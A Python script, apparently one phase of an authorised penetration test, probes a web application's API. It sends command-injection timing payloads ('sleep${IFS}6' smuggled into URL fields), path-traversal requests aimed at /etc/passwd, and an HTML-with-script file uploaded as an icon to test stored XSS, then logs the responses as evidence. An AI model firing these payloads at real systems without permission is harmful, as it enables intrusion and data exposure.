#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase14c: command-injection timing probes (caiji / upload-remote-image) + traversal + meeting-app icon ext."""
import json, os, sys, time
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody, BASE
P = "http://127.0.0.1:7897"
T = open(os.path.join(HERE, "token_p14.txt"), encoding="utf-8").read().strip()
out = []

def call(tag, method, path, token=None, body=None, files=None, form=None, timeout=45, gap=1.3, limit=800):
    r = send(method, path, token=token, json_body=body, files=files, form=form, proxy=P, timeout=timeout)
    j = jbody(r, limit)
    out.append({"tag": tag, "method": method, "path": path, "auth": bool(token), "status": r.get("status"),
                "ms": r.get("ms"), "body": j,
                "ctype": (r.get("headers") or {}).get("Content-Type")})
    print(tag, r.get("status"), "ms=%s" % r.get("ms"), json.dumps(j, ensure_ascii=False)[:260], flush=True)
    if gap:
        time.sleep(gap)
    return r, j

# 1) command-injection timing: caiji/xianyu
r, j = call("caiji_baseline", "POST", "/api/caiji/xianyu", token=T, body={"url": "https://example.com/"}, timeout=45)
base_ms = r.get("ms")
call("caiji_semicolon", "POST", "/api/caiji/xianyu", token=T, body={"url": "https://example.com/?q=1;sleep${IFS}6;"}, timeout=45)
call("caiji_dollar", "POST", "/api/caiji/xianyu", token=T, body={"url": "https://example.com/?q=$(sleep${IFS}6)"}, timeout=45)
call("caiji_pipe", "POST", "/api/caiji/xianyu", token=T, body={"url": "https://example.com/?q=1|sleep${IFS}6"}, timeout=45)

# 2) upload-remote-image timing
call("remote_baseline", "POST", "/api/order/upload-remote-image", token=T, body={"url": "https://example.com/"}, timeout=45)
call("remote_semicolon", "POST", "/api/order/upload-remote-image", token=T, body={"url": "https://example.com/?q=1;sleep${IFS}6;"}, timeout=45)
call("remote_dollar", "POST", "/api/order/upload-remote-image", token=T, body={"url": "https://example.com/?q=$(sleep${IFS}6)"}, timeout=45)

# 3) traversal reads (safe system files only)
for tag, p in [
    ("trav_order_image_enc", "/api/order/image/..%2f..%2f..%2fetc%2fpasswd"),
    ("trav_order_image_dbl", "/api/order/image/..%252f..%252f..%252fetc%252fpasswd"),
    ("trav_order_image_mix", "/api/order/image/....//....//....//etc/passwd"),
    ("trav_meeting_dl_enc", "/api/meeting-app/download/..%2f..%2f..%2fetc%2fpasswd"),
    ("trav_meeting_dl_mix", "/api/meeting-app/download/....//....//etc/passwd"),
    ("trav_chat_image_enc", "/api/chat/image/..%2f..%2f..%2fetc%2fpasswd"),
]:
    call(tag, "GET", p, timeout=25)

# 4) meeting-app config: anonymous denied + icon with html filename/content
call("appconfig_anon", "POST", "/api/meeting-app/config", form={"meetingId": "6zwt5yr7kscb", "appName": "x"})
html_bytes = b"<html><script>document.title='p14'</script></html>"
r, j = call("appconfig_icon_html", "POST", "/api/meeting-app/config", token=T,
            form={"meetingId": "6zwt5yr7kscb", "appName": "p14mx7k2q", "version": "1.0", "origin": BASE},
            files=[("icon", "p14icon.html", "text/html", html_bytes)])
d = (j or {}).get("data") or {}
icon = ((d.get("config") or {}).get("icon") or "")
print("icon path:", icon, flush=True)
if icon:
    rr = send("GET", icon, proxy=P, timeout=25)
    hd = {k: v for k, v in (rr.get("headers") or {}).items() if k.lower() in ("content-type", "content-disposition", "x-content-type-options")}
    out.append({"tag": "appconfig_icon_fetch", "path": icon, "status": rr.get("status"), "len": len(rr.get("body") or b""), "headers": hd, "preview": (rr.get("body") or b"")[:120].decode("utf-8", "replace")})
    print("icon fetch:", rr.get("status"), hd, (rr.get("body") or b"")[:80], flush=True)
    time.sleep(1.2)

json.dump(out, open(os.path.join(HERE, "evidence", "p14_cmd_traversal.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved; base_ms=%s" % base_ms)
